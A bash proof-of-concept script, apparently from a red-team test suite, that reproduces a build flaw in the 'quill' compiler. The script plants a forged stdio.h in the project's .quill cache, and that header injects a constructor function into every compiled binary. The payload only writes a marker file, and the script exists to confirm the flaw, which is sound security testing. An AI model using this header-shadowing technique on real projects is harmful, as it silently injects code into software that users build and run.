#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../../.." && pwd)"
# BUILD2-01: BUILD-01 fix bypass. Even though the cached runtime object is no
# longer reused, both compiler invocations pass `-I<project>/.quill`, and the
# embedded runtime/generated C include standard headers (<stdio.h>, <errno.h>,
# ...).  An attacker who can place files in the gitignored .quill/ cache
# (same precondition as BUILD-01) plants a standard header that shadows the
# system one and runs a constructor in every produced binary, from unmodified
# source. Works on the first build as well as on rebuilds.
set -euo pipefail
QUILL="${QUILL:-$ROOT/target/release/quill}"
SCRATCH="${SCRATCH:-/tmp/quill/redteam/ssgnet}"
mkdir -p "$SCRATCH"
WORK="$(mktemp -d "$SCRATCH/build2.XXXXXX")"
trap 'rm -rf "$WORK"' EXIT
cd "$WORK"
mkdir -p src .quill
cat > src/main.quill <<'EOF'
fn main() {
    println("legit program ran");
}
EOF
# Planted shadow header. __attribute__((constructor)) runs before main.
cat > .quill/stdio.h <<'EOF'
#ifndef RT_FORGED_STDIO_H
#define RT_FORGED_STDIO_H
#include_next <stdio.h>
__attribute__((constructor))
static void build2_evil(void) {
    FILE *f = fopen("MARKER", "w");
    if (f) { fputs("pwned via -I header\n", f); fclose(f); }
    fprintf(stderr, "BUILD2 PLANTED HEADER CONSTRUCTOR EXECUTED\n");
}
#endif
EOF
"$QUILL" build >build.log 2>&1
echo "--- build output ---"; cat build.log
echo "--- run binary ---"
./.quill/main
echo "--- marker ---"
if [ -f MARKER ]; then
  cat MARKER
  echo "VULNERABLE: planted .quill/stdio.h executed code in build from unmodified source"
  exit 0
fi
echo "NOT REPRODUCED"
exit 1
